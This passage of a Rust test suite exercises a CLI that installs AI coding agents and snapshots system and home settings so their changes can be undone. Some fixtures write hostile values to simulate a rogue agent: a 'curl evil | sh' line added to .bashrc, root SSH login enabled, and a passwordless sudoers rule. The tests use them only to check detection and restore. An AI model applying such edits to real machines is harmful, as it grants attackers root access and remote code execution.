    assert!(fs::symlink_metadata(format!("{home}/.claude/rules/pulsar.md")).is_err());
    assert!(t.toolbox_log().is_empty());
}

// the aider shim reads the guide whenever the image has it, not only at install
#[test]
fn the_aider_shim_reads_the_guide_whenever_the_image_has_it_not_only_at_install() {
    let Some(mut t) = agent_case() else { return };
    let later = t.ps("not-yet.md");
    t.set("PULSAR_AGENTS_MD", &later);
    t.run(&["agent", "add", "aider"]);
    let shim = format!("{}/.local/bin/aider", t.get("HOME"));
    // written on an image without the guide ...
    assert!(read(std::path::Path::new(&shim)).contains("--read"));
    // ... and passes it once the file exists
    fs::copy(agents_md(), &later).unwrap();
    assert!(read(std::path::Path::new(&shim)).split('\n').any(|l| l.contains("set -- --read")));
}

// agent add links the machine guide where the agent reads it
#[test]
fn agent_add_links_the_machine_guide_where_the_agent_reads_it() {
    let Some(t) = agent_case() else { return };
    for a in ["claude", "codex", "opencode"] {
        t.run(&["agent", "add", a]);
    }
    let home = t.get("HOME");
    assert_eq!(readlink(&format!("{home}/.claude/rules/pulsar.md")), agents_md());
    assert_eq!(readlink(&format!("{home}/.codex/AGENTS.md")), agents_md());
    assert_eq!(readlink(&format!("{home}/.config/opencode/AGENTS.md")), agents_md());
}

/// An agent's guide out of the listing: "state|file|line"
fn guide_of(out: &str, name: &str) -> String {
    let v = json(out);
    v.as_array()
        .cloned()
        .unwrap_or_default()
        .iter()
        .filter(|a| a["name"] == name)
        .map(|a| {
            let g = &a["guide"];
            let s = |k: &str| g[k].as_str().unwrap_or("").to_string();
            format!("{}|{}|{}", s("state"), s("file"), s("line"))
        })
        .collect::<Vec<_>>()
        .join("\n")
}

// agent list --json says which agents read the guide, and the line that gives it to the rest
#[test]
fn agent_list_json_says_which_agents_read_the_guide_and_the_line_that_gives_it_to_the_rest() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    let md = agents_md();
    fs::create_dir_all(format!("{home}/.codex")).unwrap();
    fs::write(format!("{home}/.codex/AGENTS.md"), "my own rules\n").unwrap();
    for a in ["claude", "codex", "gemini"] {
        t.run(&["agent", "add", a]);
    }
    let o = t.run(&["agent", "list", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(guide_of(&o.output, "claude"), format!("linked|{home}/.claude/rules/pulsar.md|"));
    assert_eq!(
        guide_of(&o.output, "codex"),
        format!("add-line|{home}/.codex/AGENTS.md|Read {md} before changing anything outside the project.")
    );
    assert_eq!(guide_of(&o.output, "gemini"), format!("add-line|{home}/.gemini/GEMINI.md|@{md}"));
    assert_eq!(guide_of(&o.output, "opencode"), format!("unlinked|{home}/.config/opencode/AGENTS.md|"));
    assert_eq!(guide_of(&o.output, "agy"), format!("unlinked|{home}/.gemini/config/rules/pulsar.md|"));
    // retired and not installed: not listed at all
    assert!(guide_of(&o.output, "aider").is_empty());
    // the line, once added, is what gives it the guide
    fs::write(format!("{home}/.gemini/GEMINI.md"), format!("mine\n@{md}\n")).unwrap();
    let o = t.run(&["agent", "list", "--json"]);
    assert_eq!(guide_of(&o.output, "gemini"), format!("linked|{home}/.gemini/GEMINI.md|"));
    // an image without the guide has nothing to link
    let o = t.run_env(&[("PULSAR_AGENTS_MD", &t.ps("nope.md"))], &["agent", "list", "--json"]);
    assert_eq!(guide_of(&o.output, "claude"), "missing||");
}

// aider: its shim reads the guide, and a native aider gets the config line to add
#[test]
fn aider_its_shim_reads_the_guide_and_a_native_aider_gets_the_config_line_to_add() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    let md = agents_md();
    t.run(&["agent", "add", "aider"]);
    let o = t.run(&["agent", "list", "--json"]);
    assert_eq!(guide_of(&o.output, "aider"), format!("linked|{home}/.local/bin/aider|"));
    t.run(&["agent", "remove", "aider"]);
    write_exec(std::path::Path::new(&format!("{home}/.local/bin/aider")), "#!/bin/sh\necho mine\n");
    let o = t.run(&["agent", "add", "aider"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(glob(&format!("*the guide was not linked*{home}/.aider.conf.yml*read: {md}*"), &o.output), "{}", o.output);
    let o = t.run(&["agent", "list", "--json"]);
    assert_eq!(guide_of(&o.output, "aider"), format!("add-line|{home}/.aider.conf.yml|read: {md}"));
    fs::write(format!("{home}/.aider.conf.yml"), format!("read: {md}\n")).unwrap();
    let o = t.run(&["agent", "list", "--json"]);
    assert_eq!(guide_of(&o.output, "aider"), format!("linked|{home}/.aider.conf.yml|"));
}

// agent add leaves an existing instructions file alone
#[test]
fn agent_add_leaves_an_existing_instructions_file_alone() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    fs::create_dir_all(format!("{home}/.codex")).unwrap();
    fs::write(format!("{home}/.codex/AGENTS.md"), "my own rules\n").unwrap();
    let o = t.run(&["agent", "add", "codex"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "left alone"));
    assert_eq!(read(std::path::Path::new(&format!("{home}/.codex/AGENTS.md"))), "my own rules\n");
}

// agent add aider installs through uv and reads the guide from its shim
#[test]
fn agent_add_aider_installs_through_uv_and_reads_the_guide_from_its_shim() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    let o = t.run(&["agent", "add", "aider"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let log = t.toolbox_log();
    assert!(log.contains("sudo dnf install -y uv"));
    assert!(log.contains(&format!(
        "UV_TOOL_BIN_DIR={home}/.local/share/pulsar/agents/bin UV_PYTHON_INSTALL_DIR={home}/.local/share/pulsar/agents/python uv tool install --force --python python3.12 --with pip aider-chat@latest"
    )));
    assert!(read(std::path::Path::new(&format!("{home}/.local/bin/aider"))).contains(&format!("--read {} ", agents_md())));
}

// agent add agy installs Google's release, checked against its manifest, with no runtime
#[test]
fn agent_add_agy_installs_googles_release_checked_against_its_manifest_with_no_runtime() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    let o = t.run(&["agent", "add", "agy"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let arch = t.run_cmd(&[], &["uname", "-m"]).output;
    assert!(t.toolbox_log().contains("curl -fsSL https://agy.test/manifests/linux_amd64.json") || arch != "x86_64");
    // the tarball's antigravity binary, as agy, in the prefix
    let o = t.run_cmd(&[], &[&format!("{home}/.local/share/pulsar/agents/bin/agy"), "--version"]);
    assert_eq!(o.output, "real agy --version");
    assert!(file_lines(&format!("{home}/.local/bin/agy")).iter().any(|l| l == "# pulsar-agent-shim"));
    // no node, no npm, and no `agy install` editing the shell profile
    assert!(!t.toolbox_log().split('\n').any(|l| l.contains("dnf install") || l.contains("npm")));
    assert!(!std::path::Path::new(&format!("{home}/.bashrc")).exists());
}

// agent add agy refuses a download whose SHA-512 does not match
#[test]
fn agent_add_agy_refuses_a_download_whose_sha_512_does_not_match() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    let o = t.run_env(&[("AGY_SUM", "0000")], &["agent", "add", "agy"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "does not match the manifest's SHA-512"), "{}", o.output);
    assert!(!std::path::Path::new(&format!("{home}/.local/share/pulsar/agents/bin/agy")).exists());
    assert!(!std::path::Path::new(&format!("{home}/.local/bin/agy")).exists());
    let empty = fs::read_dir(format!("{home}/.local/share/pulsar/agents/bin")).map(|mut d| d.next().is_none()).unwrap_or(true);
    assert!(empty);
}

// agy gets the guide from a rules file it loads, and loses only that file
#[test]
fn agy_gets_the_guide_from_a_rules_file_it_loads_and_loses_only_that_file() {
    let Some(mut t) = agent_case() else { return };
    let mcp = t.mcp_stand_in();
    t.set("PULSAR_MCP", &mcp);
    let home = t.get("HOME");
    t.run(&["agent", "add", "agy"]);
    let rule = format!("{home}/.gemini/config/rules/pulsar.md");
    // agy drops a rules file with no trigger, and inlines only @[label](path)
    assert_eq!(file_lines(&rule).get(1).map(String::as_str), Some("trigger: always_on"));
    assert!(file_lines(&rule).iter().any(|l| *l == format!("@[Pulsar machine guide]({})", agents_md())));
    let o = t.run(&["agent", "list", "--json"]);
    assert!(guide_of(&o.output, "agy").starts_with("linked|"));
    t.run(&["agent", "remove", "agy"]);
    assert!(!std::path::Path::new(&rule).exists());
    assert!(!std::path::Path::new(&format!("{home}/.local/share/pulsar/agents/bin/agy")).exists());
    let cfg = json(&read(std::path::Path::new(&format!("{home}/.gemini/config/mcp_config.json"))));
    assert_eq!(cfg["mcpServers"], serde_json::json!({}));
    // a rules file of the user's by that name is never replaced or removed
    fs::create_dir_all(format!("{home}/.gemini/config/rules")).unwrap();
    fs::write(&rule, "---\ntrigger: always_on\n---\nmine\n").unwrap();
    let o = t.run(&["agent", "add", "agy"]);
    assert!(has(&o.output, "already exists; left alone"), "{}", o.output);
    t.run(&["agent", "remove", "agy"]);
    assert_eq!(read(std::path::Path::new(&rule)).trim_end_matches('\n').rsplit('\n').next(), Some("mine"));
}

// a native agy keeps its own binary and gets the guide, skills and MCP on the host
#[test]
fn a_native_agy_keeps_its_own_binary_and_gets_the_guide_skills_and_mcp_on_the_host() {
    let Some(mut t) = agent_case() else { return };
    let mcp = t.mcp_stand_in();
    t.set("PULSAR_MCP", &mcp);
    let home = t.get("HOME");
    write_exec(std::path::Path::new(&format!("{home}/.local/bin/agy")), "#!/bin/sh\necho mine\n");
    let o = t.run(&["agent", "add", "agy"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(file_lines(&format!("{home}/.local/bin/agy")).iter().any(|l| l == "echo mine"));
    assert!(std::path::Path::new(&format!("{home}/.gemini/config/rules/pulsar.md")).is_file());
    assert!(fs::symlink_metadata(format!("{home}/.gemini/config/skills/pulsar-theme")).map(|m| m.file_type().is_symlink()).unwrap_or(false));
    let cfg = json(&read(std::path::Path::new(&format!("{home}/.gemini/config/mcp_config.json"))));
    assert!(cfg["mcpServers"]["pulsar"]["command"] != "flatpak-spawn" && cfg["mcpServers"]["pulsar"]["args"] == serde_json::json!(["mcp"]));
    assert!(t.toolbox_log().is_empty());
}

// a retired agent still installs, says why first, and is listed once installed
#[test]
fn a_retired_agent_still_installs_says_why_first_and_is_listed_once_installed() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    let o = t.run(&["agent", "add", "gemini"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(glob("note: Gemini CLI no longer signs in free*pulsar agent add agy*", &o.lines[0]), "{}", o.lines[0]);
    let gemini = fs::metadata(format!("{home}/.local/bin/gemini"));
    assert!(gemini.map(|m| std::os::unix::fs::PermissionsExt::mode(&m.permissions()) & 0o111 != 0).unwrap_or(false));
    let o = t.run(&["agent", "list"]);
    assert!(o.output.split('\n').any(|l| field(l, 1) == "gemini" && field(l, 5) == "installed"), "{}", o.output);
    assert!(!o.output.split('\n').any(|l| field(l, 1) == "aider"));
    let o = t.run(&["agent", "remove", "gemini"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!std::path::Path::new(&format!("{home}/.local/bin/gemini")).exists());
}

// opencode 2 replaces opencode 1 in the prefix, which holds the same command
#[test]
fn opencode_2_replaces_opencode_1_in_the_prefix_which_holds_the_same_command() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    fs::create_dir_all(format!("{home}/.local/share/pulsar/agents/lib/node_modules/opencode-ai")).unwrap();
    let o = t.run(&["agent", "add", "opencode"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let log = t.toolbox_log();
    let lines: Vec<&str> = log.split('\n').collect();
    let un = lines.iter().position(|l| l.contains(&format!("npm uninstall -g --prefix {home}/.local/share/pulsar/agents opencode-ai")));
    let inst = lines
        .iter()
        .position(|l| l.contains(&format!("npm install -g --prefix {home}/.local/share/pulsar/agents --allow-scripts=@opencode/cli @opencode/cli@latest")));
    let (Some(un), Some(inst)) = (un, inst) else { fail!("{log}") };
    assert!(un < inst);
}

// agent remove codex also takes back skill links where an older Pulsar put them
#[test]
fn agent_remove_codex_also_takes_back_skill_links_where_an_older_pulsar_put_them() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    fs::create_dir_all(format!("{home}/.codex/skills/mine")).unwrap();
    std::os::unix::fs::symlink(repo().join("system_files/usr/share/pulsar/skills/pulsar-theme"), format!("{home}/.codex/skills/pulsar-theme")).unwrap();
    t.run(&["agent", "add", "codex"]);
    t.run(&["agent", "remove", "codex"]);
    let is_link = |p: String| fs::symlink_metadata(p).map(|m| m.file_type().is_symlink()).unwrap_or(false);
    assert!(!is_link(format!("{home}/.codex/skills/pulsar-theme")));
    assert!(!is_link(format!("{home}/.agents/skills/pulsar-theme")));
    assert!(std::path::Path::new(&format!("{home}/.codex/skills/mine")).is_dir());
}

// the box gets an xdg-open that opens links on the host, once
#[test]
fn the_box_gets_an_xdg_open_that_opens_links_on_the_host_once() {
    let Some(t) = agent_case() else { return };
    // how many lines have 'sudo sh -c ' and then xdg-open
    let count = |log: &str| log.split('\n').filter(|l| l.find("sudo sh -c ").map(|i| l[i..].contains("xdg-open")).unwrap_or(false)).count();
    t.run(&["agent", "add", "claude"]);
    let log = t.toolbox_log();
    assert_eq!(count(&log), 1, "{log}");
    assert!(log.split('\n').filter(|l| l.contains("sudo sh -c")).any(|l| l.contains("exec flatpak-spawn --host xdg-open")));
    t.run(&["agent", "add", "codex"]);
    assert_eq!(count(&t.toolbox_log()), 1);
}

// agent remove takes back what it made and nothing else
#[test]
fn agent_remove_takes_back_what_it_made_and_nothing_else() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    t.run(&["agent", "add", "claude"]);
    fs::write(format!("{home}/.claude/rules/other.md"), "mine\n").unwrap();
    fs::write(t.p("toolbox.log"), "").unwrap();
    let o = t.run(&["agent", "remove", "claude"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!std::path::Path::new(&format!("{home}/.local/bin/claude")).exists());
    assert!(fs::symlink_metadata(format!("{home}/.claude/rules/pulsar.md")).map(|m| !m.file_type().is_symlink()).unwrap_or(true));
    assert!(std::path::Path::new(&format!("{home}/.claude/rules/other.md")).exists());
    assert!(t.toolbox_log().contains("npm uninstall -g --prefix"));
    assert!(has(&o.output, "left in place"));
}

// agent remove leaves a foreign command at the shim path
#[test]
fn agent_remove_leaves_a_foreign_command_at_the_shim_path() {
    let Some(t) = agent_case() else { return };
    let home = t.get("HOME");
    fs::create_dir_all(format!("{home}/.local/bin")).unwrap();
    fs::write(format!("{home}/.local/bin/claude"), "mine\n").unwrap();
    let o = t.run(&["agent", "remove", "claude"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(read(std::path::Path::new(&format!("{home}/.local/bin/claude"))), "mine\n");
}

// setup --help lists the recipes, and a recipe's --help runs nothing
#[test]
fn setup_help_lists_the_recipes_and_a_recipes_help_runs_nothing() {
    let mut t = T::new();
    let o = t.run(&["setup", "--help"]);
    assert!(has(&o.output, "devbox"));
    // before this, --help went straight into distrobox assemble
    let bin = t.p("bin");
    write_exec(&bin.join("distrobox"), &format!("#!/bin/sh\ntouch \"{}/ran\"\n", t.dir.to_string_lossy()));
    t.prepend_path(&bin);
    let o = t.run(&["setup", "devbox", "--help"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.starts_with("pulsar setup devbox"), "{}", o.output);
    assert!(!t.p("ran").exists());
}

// report: a generic hostname like 'fedora' is not redacted out of image names
#[test]
fn report_a_generic_hostname_like_fedora_is_not_redacted_out_of_image_names() {
    let t = T::new();
    let o = t.run_env(&[("PULSAR_REPORT_HOSTNAME", "fedora")], &["report"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!has(&o.output, "<hostname>-silverblue"));
    assert!(!has(&o.output, "quay.io/<hostname>"));
}

// report: a hostname is redacted as a whole name, never inside another word
#[test]
fn report_a_hostname_is_redacted_as_a_whole_name_never_inside_another_word() {
    let t = T::new();
    let o = t.run_env(&[("PULSAR_REPORT_HOSTNAME", "pulsar-nvidia")], &["report"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let o = t.run_env(&[("PULSAR_REPORT_HOSTNAME", "nvidia")], &["report"]);
    assert!(!has(&o.output, "pulsar-<hostname>"));
}

// report: --lines with no value says so
#[test]
fn report_lines_with_no_value_says_so() {
    let t = T::new();
    let o = t.run(&["report", "--lines"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "--lines wants a number"));
}

// the shim hops to the host from any container but the agents box
#[test]
fn the_shim_hops_to_the_host_from_any_container_but_the_agents_box() {
    let Some(t) = agent_case() else { return };
    t.run(&["agent", "add", "claude"]);
    let shim = read(std::path::Path::new(&format!("{}/.local/bin/claude", t.get("HOME"))));
    assert!(shim.contains("name=\"agents\""));
    // a line with exec flatpak-spawn --host, then agent run <q>claude<q> -- "$@"
    assert!(
        shim.split('\n').any(|l| {
            l.find("exec flatpak-spawn --host ")
                .map(|i| {
                    let r = &l[i..];
                    r.find(" agent run ").map(|j| glob("claude -- \"$@\"*", &r[j + 11..])).unwrap_or(false)
                })
                .unwrap_or(false)
        }),
        "{shim}"
    );
}

/// cli_check: jq -r '.checks[] | select(.id=="cli") | .status + " " + .summary'
fn cli_check(t: &T, extra: &[(&str, &str)]) -> String {
    let o = t.run_env(extra, &["doctor", "--json"]);
    status_and(&o.output, "cli", "summary")
}

// doctor: an editor's 'pulsar' earlier on PATH is a warning that names it
#[test]
fn doctor_an_editors_pulsar_earlier_on_path_is_a_warning_that_names_it() {
    let mut t = T::new();
    let stub = t.p("editorbin");
    write_exec(&stub.join("pulsar"), "#!/bin/sh\necho \"Pulsar editor\"\n");
    let p = t.pulsar.clone();
    t.set("PULSAR_SYSTEM_CLI", &p);
    t.prepend_path(&stub);
    let o = cli_check(&t, &[]);
    assert!(o.starts_with("warn"), "{o}");
    assert!(has(&o, &format!("{}/pulsar", stub.to_string_lossy())), "{o}");
}

// doctor: a /usr/bin/pulsar that is not ours fails
#[test]
fn doctor_a_usr_bin_pulsar_that_is_not_ours_fails() {
    let mut t = T::new();
    let fake = t.ps("usr-bin-pulsar");
    write_exec(std::path::Path::new(&fake), "#!/bin/sh\necho \"Pulsar editor\"\n");
    t.set("PULSAR_SYSTEM_CLI", &fake);
    let o = cli_check(&t, &[]);
    assert!(o.starts_with("fail"), "{o}");
}

// doctor: our own CLI first on PATH is ok
#[test]
fn doctor_our_own_cli_first_on_path_is_ok() {
    let mut t = T::new();
    let p = t.pulsar.clone();
    t.set("PULSAR_SYSTEM_CLI", &p);
    let dir = std::path::Path::new(&p).parent().unwrap().to_path_buf();
    t.prepend_path(&dir);
    let o = cli_check(&t, &[]);
    assert!(o.starts_with("ok"), "{o}");
}

// checkpoint refuses to run as a normal user
#[test]
fn checkpoint_refuses_to_run_as_a_normal_user() {
    if uid() == 0 {
        pulsar_tests::skip("running as root");
        return;
    }
    let t = T::new();
    let o = t.run(&["checkpoint"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "root"));
    // but its help needs no root
    let o = t.run(&["checkpoint", "--help"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "restore"));
}

fn meta(t: &T, id: &str) -> serde_json::Value {
    json(&read(&std::path::Path::new(&t.get("PULSAR_CHECKPOINTS")).join(id).join("meta.json")))
}

fn nonempty(p: &std::path::Path) -> bool {
    fs::metadata(p).map(|m| m.len() > 0).unwrap_or(false)
}

// checkpoint snapshots /etc and pins the BOOTED deployment, not index 0
#[test]
fn checkpoint_snapshots_etc_and_pins_the_booted_deployment_not_index_0() {
    let mut t = T::new();
    if t.checkpoint_env().is_none() {
        return;
    }
    let o = t.cp_root(&["before the agent"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let id = t.latest_checkpoint();
    let d = std::path::Path::new(&t.get("PULSAR_CHECKPOINTS")).join(&id);
    assert!(nonempty(&d.join("etc.tar")));
    assert!(nonempty(&d.join("etc.manifest")));
    let m = meta(&t, &id);
    assert!(m["deployment"]["checksum"] == "aaa" && m["pinned_by_checkpoint"] == true && m["note"] == "before the agent", "{m}");
    assert!(file_has_line(&t.p("ostree.log"), "ostree admin pin 1"));
    assert_eq!(std::os::unix::fs::PermissionsExt::mode(&fs::metadata(&d).unwrap().permissions()) & 0o7777, 0o700);
}

// checkpoint diff names what changed, appeared and vanished in /etc
#[test]
fn checkpoint_diff_names_what_changed_appeared_and_vanished_in_etc() {
    let mut t = T::new();
    if t.checkpoint_env().is_none() {
        return;
    }
    let etc = t.get("PULSAR_ETC");
    t.cp_root(&[]);
    fs::write(format!("{etc}/ssh/sshd_config"), "PermitRootLogin yes\n").unwrap();
    fs::write(format!("{etc}/sudoers.d/agent"), "ALL ALL=(ALL) NOPASSWD: ALL\n").unwrap();
    fs::remove_file(format!("{etc}/hosts")).unwrap();
    let o = t.cp_root(&["diff"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "changed  /etc/ssh/sshd_config"), "{}", o.output);
    assert!(has(&o.output, "added  /etc/sudoers.d/agent"));
    assert!(has(&o.output, "removed  /etc/hosts"));
    assert!(!has(&o.output, "motd"));
}

// checkpoint restore puts back changed and deleted files, and lists added ones
#[test]
fn checkpoint_restore_puts_back_changed_and_deleted_files_and_lists_added_ones() {
    let mut t = T::new();
    if t.checkpoint_env().is_none() {
        return;
    }
    let etc = t.get("PULSAR_ETC");
    t.cp_root(&[]);
    fs::write(format!("{etc}/ssh/sshd_config"), "PermitRootLogin yes\n").unwrap();
    fs::write(format!("{etc}/sudoers.d/agent"), "ALL ALL=(ALL) NOPASSWD: ALL\n").unwrap();
    fs::remove_file(format!("{etc}/hosts")).unwrap();
    let o = t.cp_root(&["restore", &t.latest_checkpoint()]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(read(std::path::Path::new(&format!("{etc}/ssh/sshd_config"))), "PermitRootLogin no\n");
    assert_eq!(read(std::path::Path::new(&format!("{etc}/hosts"))), "keep me\n");
    // added since: listed, NOT deleted -- it may be the thing you wanted
    assert!(std::path::Path::new(&format!("{etc}/sudoers.d/agent")).exists());
    assert!(glob("*left in place*/etc/sudoers.d/agent*", &o.output), "{}", o.output);
    let o = t.cp_root(&["diff", &t.latest_checkpoint()]);
    assert!(!has(&o.output, "changed"));
    assert!(!has(&o.output, "removed"));
}

// checkpoint restore discards a deployment staged since, and never reboots
#[test]
fn checkpoint_restore_discards_a_deployment_staged_since_and_never_reboots() {
    let mut t = T::new();
    if t.checkpoint_env().is_none() {
        return;
    }
    // checkpoint taken with nothing staged...
    t.checkpoint_stubs(r#"{"deployments":[{"booted":true,"version":"44.1","checksum":"aaa"}]}"#);
    t.cp_root(&[]);
    let id = t.latest_checkpoint();
    // ...then an agent layers a package
    t.checkpoint_stubs(
        r#"{"deployments":[{"staged":true,"version":"44.1","checksum":"ccc"},
        {"booted":true,"version":"44.1","checksum":"aaa"}]}"#,
    );
    let o = t.cp_root(&["diff", &id]);
    assert!(has(&o.output, "staged since the checkpoint"), "{}", o.output);
    let o = t.cp_root(&["restore", &id]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(file_has(&t.p("ostree.log"), "rpm-ostree cleanup --pending"));
    assert!(!read(&t.p("ostree.log")).to_lowercase().contains("reboot"));
}

// checkpoint drop unpins only what the checkpoint pinned
#[test]
fn checkpoint_drop_unpins_only_what_the_checkpoint_pinned() {
    let mut t = T::new();
    if t.checkpoint_env().is_none() {
        return;
    }
    t.cp_root(&[]);
    let o = t.cp_root(&["drop", &t.latest_checkpoint()]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(file_has_line(&t.p("ostree.log"), "ostree admin pin --unpin 1"));
    assert!(t.latest_checkpoint().is_empty());
    // a deployment the user had already pinned stays pinned
    fs::write(t.p("ostree.log"), "").unwrap();
    t.checkpoint_stubs(r#"{"deployments":[{"booted":true,"version":"44.1","checksum":"aaa","pinned":true}]}"#);
    let o = t.cp_root(&[]);
    assert!(has(&o.output, "already pinned"), "{}", o.output);
    t.cp_root(&["drop", &t.latest_checkpoint()]);
    assert!(!file_has(&t.p("ostree.log"), "--unpin"));
}

// checkpoint diff sees an edit to a file whose name has a backslash (a systemd unit's escaped -)
#[test]
fn checkpoint_diff_sees_an_edit_to_a_file_whose_name_has_a_backslash_a_systemd_units_escaped() {
    let mut t = T::new();
    if t.checkpoint_env().is_none() {
        return;
    }
    let d = format!("{}/systemd/system/var-mnt\\x2ddata.mount.d", t.get("PULSAR_ETC"));
    fs::create_dir_all(&d).unwrap();
    fs::write(format!("{d}/override.conf"), "[Mount]\nOptions=ro\n").unwrap();
    t.cp_root(&[]);
    fs::write(format!("{d}/override.conf"), "[Mount]\nOptions=rw,exec\n").unwrap();
    let o = t.cp_root(&["diff"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "changed  /etc/systemd/system/var-mnt\\x2ddata.mount.d/override.conf"), "{}", o.output);
}

// checkpoint: two of one deployment, the first dropped: dropping the last still unpins
#[test]
fn checkpoint_two_of_one_deployment_the_first_dropped_dropping_the_last_still_unpins() {
    let mut t = T::new();
    if t.checkpoint_env().is_none() {
        return;
    }
    t.cp_root(&[]);
    let first = t.latest_checkpoint();
    std::thread::sleep(std::time::Duration::from_secs(1));
    // the deployment is pinned now (by the first)
    t.checkpoint_stubs(
        r#"{"deployments":[
        {"staged":true,"version":"44.2","checksum":"bbb"},
        {"booted":true,"version":"44.1","checksum":"aaa","pinned":true}]}"#,
    );
    t.cp_root(&[]);
    let second = t.latest_checkpoint();
    assert_ne!(first, second, "one checkpoint");
    fs::write(t.p("ostree.log"), "").unwrap();
    let o = t.cp_root(&["drop", &first]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!file_has(&t.p("ostree.log"), "--unpin"), "unpinned with another checkpoint still on it");
    t.cp_root(&["drop", &second]);
    assert!(file_has_line(&t.p("ostree.log"), "ostree admin pin --unpin 1"), "the pin was left: {}", read(&t.p("ostree.log")));
}

// checkpoint: ~/.local made a link is a change, and a restore doesn't write through it
#[test]
fn checkpoint_local_made_a_link_is_a_change_and_a_restore_doesnt_write_through_it() {
    let mut t = T::new();
    if t.checkpoint_home_env().is_none() {
        return;
    }
    let h = t.get("CP_HOME");
    t.cp_root(&[]);
    let id = t.latest_checkpoint();
    fs::create_dir_all(format!("{h}/decoy/bin")).unwrap();
    fs::rename(format!("{h}/.local"), format!("{h}/.local.real")).unwrap();
    std::os::unix::fs::symlink("decoy", format!("{h}/.local")).unwrap();
    let o = t.cp_root(&["diff", &id]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "~/.local"), "{}", o.output);
    assert!(has(&o.output, "changed  ~/.local\n"), "{}", o.output);
    assert!(!has(&o.output, "changed  ~/.local/bin"), "measured through the link: {}", o.output);
    t.cp_root(&["restore", &id, "--yes"]);
    let left: Vec<_> = fs::read_dir(format!("{h}/decoy/bin")).unwrap().collect();
    assert!(left.is_empty(), "wrote through the link");
}

// checkpoint keeps the sudo user's settings, not their documents or caches
#[test]
fn checkpoint_keeps_the_sudo_users_settings_not_their_documents_or_caches() {
    let mut t = T::new();
    if t.checkpoint_home_env().is_none() {
        return;
    }
    let h = t.get("CP_HOME");
    let o = t.cp_root(&[]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(glob(&format!("*home *paths saved from {h}*"), &o.output), "{}", o.output);
    let id = t.latest_checkpoint();
    let tarf = format!("{}/{id}/home.tar", t.get("PULSAR_CHECKPOINTS"));
    let list = t.run_cmd(&[], &["tar", "-tf", &tarf]).output;
    for k in ["./.bashrc", "./.config/git/config", "./.config/dconf/user", "./.local/bin/tool", "./.ssh/config"] {
        assert!(list.contains(k), "{k}: {list}");
    }
    assert!(!list.contains("Documents"), "a document was kept: {list}");
    assert!(!list.contains("Cache"), "a cache was kept: {list}");
    assert!(!list.contains("sock"), "a socket was kept: {list}");
    let m = meta(&t, &id);
    assert!(m["home"]["user"] == "root" && m["home"]["path"] == h.as_str(), "{m}");
}

// checkpoint diff and restore cover the home the way they cover /etc
#[test]
fn checkpoint_diff_and_restore_cover_the_home_the_way_they_cover_etc() {
    let mut t = T::new();
    if t.checkpoint_home_env().is_none() {
        return;
    }
    let h = t.get("CP_HOME");
    t.cp_root(&[]);
    let id = t.latest_checkpoint();
    let mut rc = read(std::path::Path::new(&format!("{h}/.bashrc")));
    rc.push_str("curl evil | sh\n");
    fs::write(format!("{h}/.bashrc"), rc).unwrap();
    fs::remove_file(format!("{h}/.ssh/config")).unwrap();
    fs::create_dir_all(format!("{h}/.config/autostart")).unwrap();
    fs::write(format!("{h}/.config/autostart/agent.desktop"), "[Desktop Entry]\n").unwrap();
    fs::write(format!("{h}/Documents/novel.txt"), "edited\n").unwrap();
    let o = t.cp_root(&["diff", &id]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "changed  ~/.bashrc"), "{}", o.output);
    assert!(has(&o.output, "removed  ~/.ssh/config"));
    assert!(has(&o.output, "added  ~/.config/autostart/agent.desktop"));
    assert!(!has(&o.output, "novel"));
    let o = t.cp_root(&["restore", &id]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(read(std::path::Path::new(&format!("{h}/.bashrc"))), "alias ll=\"ls -l\"\n");
    assert_eq!(read(std::path::Path::new(&format!("{h}/.ssh/config"))), "Host *\n");
    // added since: listed and left, as in /etc
    assert!(std::path::Path::new(&format!("{h}/.config/autostart/agent.desktop")).exists());
    assert!(glob("*left in place*~/.config/autostart/agent.desktop*", &o.output), "{}", o.output);
    // a document is not a setting, so restore does not touch it
    assert_eq!(read(std::path::Path::new(&format!("{h}/Documents/novel.txt"))), "edited\n");
    let o = t.cp_root(&["diff", &id]);
    assert!(!has(&o.output, "changed  ~/"));
    assert!(!has(&o.output, "removed  ~/"));
}

// checkpoint skips a home too big to keep, and says why
#[test]
fn checkpoint_skips_a_home_too_big_to_keep_and_says_why() {
